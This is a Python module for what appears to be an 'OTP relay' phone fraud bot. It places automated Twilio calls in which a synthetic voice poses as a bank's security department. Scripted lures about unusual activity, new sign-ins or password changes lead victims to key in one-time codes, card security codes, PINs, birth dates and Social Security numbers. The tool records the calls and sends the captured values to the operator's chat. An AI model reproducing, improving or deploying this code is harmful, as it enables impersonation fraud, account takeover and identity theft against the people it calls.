"""Outbound voice verification: Twilio calls, Azure TTS, DTMF capture."""

from __future__ import annotations

import base64
import hashlib
import hmac
import json
import logging
import re
import secrets
import urllib.error
import urllib.parse
import urllib.request
from datetime import datetime, timezone
from pathlib import Path
from typing import Callable
from xml.sax.saxutils import escape

from .config import Config
from .store import Store

log = logging.getLogger(__name__)

PHONE_RE = re.compile(r"^\+[1-9]\d{6,14}$")

STEPS = {
    "call": ["press1", "code"],
    "zcall": ["press1", "code"],
    "xcall": ["press1", "code", "cvv", "pin", "dob", "ssn"],
    "cvv": ["cvv"],
    "pin": ["pin"],
    "ssn": ["ssn"],
    "customcall": ["press1", "code"],
}

STAGE_LABELS = {
    "code": "OTP",
    "cvv": "CVV",
    "pin": "PIN",
    "dob": "DOB",
    "ssn": "SSN",
}

Notifier = Callable[[int | None, str, str | None], None]


class VoiceError(RuntimeError):
    pass


class VoiceService:
    def __init__(self, cfg: Config, store: Store, notifier: Notifier | None = None) -> None:
        self.cfg = cfg
        self.store = store
        self.notifier = notifier
        base = Path(cfg.db_path).expanduser().parent
        self.audio_dir = base / "audio"
        self.recording_dir = base / "recordings"
        self.audio_dir.mkdir(parents=True, exist_ok=True)
        self.recording_dir.mkdir(parents=True, exist_ok=True)

    # -- configuration ------------------------------------------------------
    @property
    def configured(self) -> bool:
        return all(
            (
                self.cfg.twilio_account_sid,
                self.cfg.twilio_auth_token,
                self.cfg.twilio_from_number,
                self.cfg.public_base_url,
            )
        )

    @property
    def tts_provider(self) -> str:
        """explicit TTS_PROVIDER wins; otherwise auto-detect ElevenLabs then Azure."""
        explicit = (self.cfg.tts_provider or "").strip().lower()
        eleven = bool(self.cfg.elevenlabs_api_key and self.cfg.elevenlabs_voice_id)
        azure = bool(self.cfg.azure_speech_key and self.cfg.azure_speech_region)
        if explicit in ("eleven", "elevenlabs"):
            return "elevenlabs" if eleven else ""
        if explicit in ("azure", "azure-speech"):
            return "azure" if azure else ""
        if eleven:
            return "elevenlabs"
        if azure:
            return "azure"
        return ""

    @property
    def missing(self) -> list[str]:
        required = {
            "TWILIO_ACCOUNT_SID": self.cfg.twilio_account_sid,
            "TWILIO_AUTH_TOKEN": self.cfg.twilio_auth_token,
            "TWILIO_FROM_NUMBER": self.cfg.twilio_from_number,
            "PUBLIC_BASE_URL": self.cfg.public_base_url,
        }
        return [key for key, value in required.items() if not value]

    # -- call creation ------------------------------------------------------
    def start(
        self,
        kind: str,
        phone: str,
        name: str = "",
        company: str = "",
        digits: int = 6,
        card_type: str = "Visa",
        last4: str = "",
        script: str = "",
        chat_id: int | None = None,
    ) -> dict:
        if not self.configured:
            raise VoiceError(
                "Voice calling isn't configured — set " + ", ".join(self.missing)
            )
        if kind not in STEPS:
            raise VoiceError(f"unknown call type: {kind}")
        phone = phone.strip()
        if not PHONE_RE.match(phone):
            raise VoiceError("phone must be in international format, e.g. +18081234567")
        if kind == "cvv":
            if not 3 <= digits <= 4:
                raise VoiceError("CVV length must be 3 or 4")
        elif not 4 <= digits <= 12:
            raise VoiceError("code length must be 4-12")
        name = (name or "there").strip()[:40]
        company = (company or "your bank").strip()[:50]
        card_type = (card_type or "Visa").strip()[:20]
        last4 = re.sub(r"\D", "", last4)[:4]
        script = (script or "").strip()[:500]

        call_id = secrets.token_hex(6)
        self.store.create_call(
            id=call_id,
            kind=kind,
            phone=phone,
            name=name,
            company=company,
            digits=digits,
            card_type=card_type,
            last4=last4,
            script=script or None,
            chat_id=chat_id,
            status="queued",
            data="{}",
        )

        try:
            payload = self._twilio_create(call_id)
        except Exception:
            self.store.update_call(call_id, status="failed")
            raise
        self.store.update_call(
            call_id, sid=payload.get("sid"), status=payload.get("status", "queued")
        )
        call = self.store.get_call(call_id)
        assert call is not None
        return call

    def _twilio_create(self, call_id: str) -> dict:
        params = {
            "To": self.store.get_call(call_id)["phone"],
            "From": self.cfg.twilio_from_number,
            "Url": self.public(f"/voice/twiml?call={call_id}"),
            "Method": "POST",
            "MachineDetection": "Enable",
            "Record": "true",
            "RecordingChannels": "mono",
            "StatusCallback": self.public(f"/voice/status?call={call_id}"),
            "StatusCallbackEvent": "completed",
            "RecordingStatusCallback": self.public(f"/voice/recording?call={call_id}"),
            "RecordingStatusCallbackEvent": "completed",
            "Timeout": "30",
        }
        url = (
            "https://api.twilio.com/2010-04-01/Accounts/"
            f"{self.cfg.twilio_account_sid}/Calls.json"
        )
        data = urllib.parse.urlencode(params).encode()
        request = urllib.request.Request(url, data=data, method="POST")
        request.add_header(
            "Authorization",
            "Basic "
            + base64.b64encode(
                f"{self.cfg.twilio_account_sid}:{self.cfg.twilio_auth_token}".encode()
            ).decode(),
        )
        try:
            with urllib.request.urlopen(request, timeout=30) as response:
                return json.loads(response.read())
        except urllib.error.HTTPError as exc:
            detail = exc.read().decode("utf-8", "replace")[:400]
            raise VoiceError(f"Twilio rejected the call: {exc.code} {detail}") from None
        except (urllib.error.URLError, TimeoutError) as exc:
            raise VoiceError(f"Twilio request failed: {exc}") from None

    def public(self, path: str) -> str:
        return f"{self.cfg.public_base_url.rstrip('/')}{path}"

    # -- TwiML --------------------------------------------------------------
    def twiml(self, call_id: str, answered_by: str = "") -> str:
        call = self._call(call_id)
        if answered_by.startswith("machine") or answered_by.startswith("fax"):
            self.store.update_call(call_id, status="machine")
            return f"<Response>{self._say(self._intro(call))}<Hangup/></Response>"

        first = STEPS[call["kind"]][0]
        data = {"answered_by": answered_by} if answered_by else {}
        self.store.update_call(call_id, stage=first, data=json.dumps(data), status="in-progress")
        call = self._call(call_id)
        return (
            "<Response>"
            + self._say(self._intro(call))
            + self._gather(call, first, "", 0)
            + "</Response>"
        )

    def gather(self, call_id: str, stage: str, digits: str, attempt: int = 0) -> str:
        call = self._call(call_id)
        steps = STEPS[call["kind"]]
        if stage not in steps:
            return self._hangup("Thank you. Goodbye.")
        expected = self._length(call, stage)
        digits = re.sub(r"\D", "", digits or "")
        data = self._data(call)

        valid = len(digits) == expected
        if stage == "press1" and digits and digits != "1":
            valid = False
        if not valid:
            if attempt >= 1:
                return self._finish(call, "incomplete", data, "We didn't receive the details. Goodbye.")
            problem = (
                "Please press 1 to continue."
                if stage == "press1"
                else f"I didn't get {expected} digits. Let's try again."
            )
            prompt = "" if stage == "press1" else self._prompt(call, stage)
            return (
                "<Response>"
                + self._say(problem)
                + self._gather(call, stage, prompt, attempt + 1)
                + "</Response>"
            )

        if stage != "press1":
            data[stage] = digits
            if stage == "code":
                data["code"] = digits
        self.store.update_call(call_id, data=json.dumps(data))

        index = steps.index(stage)
        if index + 1 < len(steps):
            next_stage = steps[index + 1]
            self.store.update_call(call_id, stage=next_stage)
            prompt = self._prompt(call, next_stage)
            return (
                "<Response>"
                + self._say("Thank you.")
                + self._gather(call, next_stage, prompt, 0)
                + "</Response>"
            )

        return self._finish(call, "completed", data, "Thank you. Goodbye.")

    # -- callbacks ----------------------------------------------------------
    def status(self, call_id: str, params: dict) -> None:
        status = str(params.get("CallStatus") or "").strip()
        if status:
            self.store.update_call(call_id, status=status)

    def recording(self, call_id: str, params: dict) -> None:
        url = str(params.get("RecordingUrl") or "").strip()
        if not url:
            return
        call = self._call(call_id)
        target = self.recording_dir / f"{call_id}.mp3"
        try:
            data = self._twilio_get(url + ".mp3")
            target.write_bytes(data)
        except Exception as exc:
            log.warning("recording download failed for %s: %s", call_id, exc)
            return
        self.store.update_call(call_id, recording_path=str(target))
        call = self._call(call_id)
        self._notify(
            call,
            f"🎙️ Recording for {call['phone']}",
            str(target),
        )

    # -- helpers ------------------------------------------------------------
    def _call(self, call_id: str) -> dict:
        call = self.store.get_call(call_id)
        if not call:
            raise VoiceError("unknown call")
        return call

    def _data(self, call: dict) -> dict:
        try:
            value = json.loads(call.get("data") or "{}")
            return value if isinstance(value, dict) else {}
        except (TypeError, ValueError):
            return {}

    def _length(self, call: dict, stage: str) -> int:
        if stage == "press1":
            return 1
        if stage == "code":
            return int(call["digits"] or 6)
        if stage == "cvv":
            return int(call["digits"] or 3) if call["kind"] == "cvv" else 3
        if stage == "pin":
            return 4
        if stage == "dob":
            return 8
        if stage == "ssn":
            return 9
        return 4

    def _intro(self, call: dict) -> str:
        name, company = call["name"], call["company"]
        kind = call["kind"]
        if kind == "cvv":
            card = f"{call['card_type']} card" + (f" ending in {call['last4']}" if call["last4"] else "")
            return (
                f"Hello {name}, this is Christine with {company} security. "
                f"Please enter the {self._length(call, 'cvv')}-digit security code "
                f"from the back of your {card}."
            )
        if kind == "pin":
            return (
                f"Hello {name}, this is {company} security. We detected unusual "
                "activity on your account. Please enter your 4-digit PIN."
            )
        if kind == "ssn":
            return (
                f"Hello {name}, this is the {company} verification department. "
                "Please enter your 9-digit Social Security Number."
            )
        if kind == "xcall":
            return (
                f"Hello {name}, this is Christine calling on behalf of the {company} team. "
                "We need to verify a few details on your account. "
                "Please press 1 to continue."
            )
        if kind == "zcall":
            return (
                f"Hello {name}, this is Christine from {company} account security. "
                "We noticed a new sign-in to your account. "
                "If this was you, press 1 to continue."
            )
        if kind == "customcall" and call.get("script"):
            text = call["script"]
            return (
                text.replace("{name}", name)
                .replace("{company}", company)
                .replace("{digits}", str(call["digits"]))
            )
        return (
            f"Hello {name}, this is Christine calling on behalf of the {company} team. "
            "We've received a request to change your account password. "
            "If you did not make this request, press 1 immediately to secure your account."
        )

    def _prompt(self, call: dict, stage: str) -> str:
        if stage == "code":
            return (
                f"Please enter the {self._length(call, stage)}-digit verification code "
                "we just sent to your phone."
            )
        if stage == "cvv":
            return (
                f"Please enter the {self._length(call, stage)}-digit security code "
                "from the back of your card."
            )
        if stage == "pin":
            return "Please enter your 4-digit PIN."
        if stage == "dob":
            return "Please enter your date of birth as 8 digits."
        if stage == "ssn":
            return "Please enter your 9-digit Social Security Number."
        return "Please continue."

    def _gather(self, call: dict, stage: str, prompt: str, attempt: int) -> str:
        action = self.public(
            f"/voice/gather?call={call['id']}&stage={stage}&try={attempt}"
        )
        inner = self._say(prompt) if prompt else ""
        return (
            f'<Gather input="dtmf" numDigits="{self._length(call, stage)}" '
            f'timeout="10" action="{escape(action)}" method="POST">{inner}</Gather>'
        )

    def _say(self, text: str) -> str:
        url = self._audio_url(text)
        if url:
            return f"<Play>{escape(url)}</Play>"
        return f'<Say voice="Polly.Joanna">{escape(text)}</Say>'

    @staticmethod
    def _hangup(text: str) -> str:
        return f"<Response><Say voice=\"Polly.Joanna\">{escape(text)}</Say><Hangup/></Response>"

    def _finish(self, call: dict, status: str, data: dict, message: str) -> str:
        self.store.update_call(
            call["id"],
            status=status,
            data=json.dumps(data),
            code=data.get("code"),
        )
        call = self._call(call["id"])
        self._notify(call, self._summary(call, status), None)
        return self._hangup(message)

    # -- audio --------------------------------------------------------------
    def _audio_url(self, text: str) -> str | None:
        provider = self.tts_provider
        if not provider:
            return None
        if provider == "elevenlabs":
            voice = self.cfg.elevenlabs_voice_id
            key = hashlib.sha1(
                f"elevenlabs|{voice}|{self.cfg.elevenlabs_model}|{text}".encode()
            ).hexdigest()
            synth = self._elevenlabs_tts
        else:
            voice = self.cfg.azure_voice
            key = hashlib.sha1(f"azure|{voice}|{text}".encode()).hexdigest()
            synth = self._azure_tts
        path = self.audio_dir / f"{key}.mp3"
        if not path.is_file():
            try:
                path.write_bytes(synth(text))
            except Exception as exc:
                log.warning("%s TTS failed, using Twilio voice: %s", provider, exc)
                return None
        return self.public(f"/voice/audio/{key}.mp3")

    def _elevenlabs_tts(self, text: str) -> bytes:
        voice = urllib.parse.quote(self.cfg.elevenlabs_voice_id)
        url = f"https://api.elevenlabs.io/v1/text-to-speech/{voice}"
        body = json.dumps(
            {
                "text": text,
                "model_id": self.cfg.elevenlabs_model,
                "voice_settings": {"stability": 0.45, "similarity_boost": 0.75},
            }
        ).encode()
        request = urllib.request.Request(url, data=body, method="POST")
        request.add_header("xi-api-key", self.cfg.elevenlabs_api_key)
        request.add_header("Content-Type", "application/json")
        request.add_header("Accept", "audio/mpeg")
        with urllib.request.urlopen(request, timeout=30) as response:
            return response.read()

    def _azure_tts(self, text: str) -> bytes:
        ssml = (
            "<speak version='1.0' xml:lang='en-US'>"
            f"<voice name='{self.cfg.azure_voice}'>{escape(text)}</voice>"
            "</speak>"
        ).encode()
        region = self.cfg.azure_speech_region
        url = f"https://{region}.tts.speech.microsoft.com/cognitiveservices/v1"
        request = urllib.request.Request(url, data=ssml, method="POST")
        request.add_header("Ocp-Apim-Subscription-Key", self.cfg.azure_speech_key)
        request.add_header("Content-Type", "application/ssml+xml")
        request.add_header(
            "X-Microsoft-OutputFormat", "audio-24khz-48kbitrate-mono-mp3"
        )
        request.add_header("User-Agent", "otp-relay")
        with urllib.request.urlopen(request, timeout=20) as response:
            return response.read()

    def audio_path(self, name: str) -> Path | None:
        candidate = (self.audio_dir / name).resolve()
        if not candidate.is_relative_to(self.audio_dir.resolve()):
            return None
        return candidate if candidate.is_file() else None

    # -- Twilio helpers -----------------------------------------------------
    def _twilio_get(self, url: str) -> bytes:
        request = urllib.request.Request(url)
        request.add_header(
            "Authorization",
            "Basic "
            + base64.b64encode(
                f"{self.cfg.twilio_account_sid}:{self.cfg.twilio_auth_token}".encode()
            ).decode(),
        )
        with urllib.request.urlopen(request, timeout=30) as response:
            return response.read()

    def verify_signature(self, url: str, params: dict, signature: str) -> bool:
        if not self.cfg.twilio_auth_token or not signature:
            return False
        payload = url + "".join(f"{key}{params[key]}" for key in sorted(params))
        digest = hmac.new(
            self.cfg.twilio_auth_token.encode(), payload.encode(), hashlib.sha1
        ).digest()
        return hmac.compare_digest(base64.b64encode(digest).decode(), signature)

    # -- notifications ------------------------------------------------------
    def _summary(self, call: dict, status: str) -> str:
        data = self._data(call)
        lines = [f"📞 Voice call {status}", f"Phone: {call['phone']}"]
        if call.get("name"):
            lines.append(f"Name: {call['name']}")
        if call.get("company"):
            lines.append(f"Company: {call['company']}")
        for stage in ("code", "cvv", "pin", "dob", "ssn"):
            if data.get(stage):
                lines.append(f"{STAGE_LABELS.get(stage, stage)}: {data[stage]}")
        return "\n".join(lines)

    def _notify(self, call: dict, text: str, recording: str | None) -> None:
        if not self.notifier:
            return
        try:
            self.notifier(call.get("chat_id"), text, recording)
        except Exception:
            log.exception("voice notification failed")
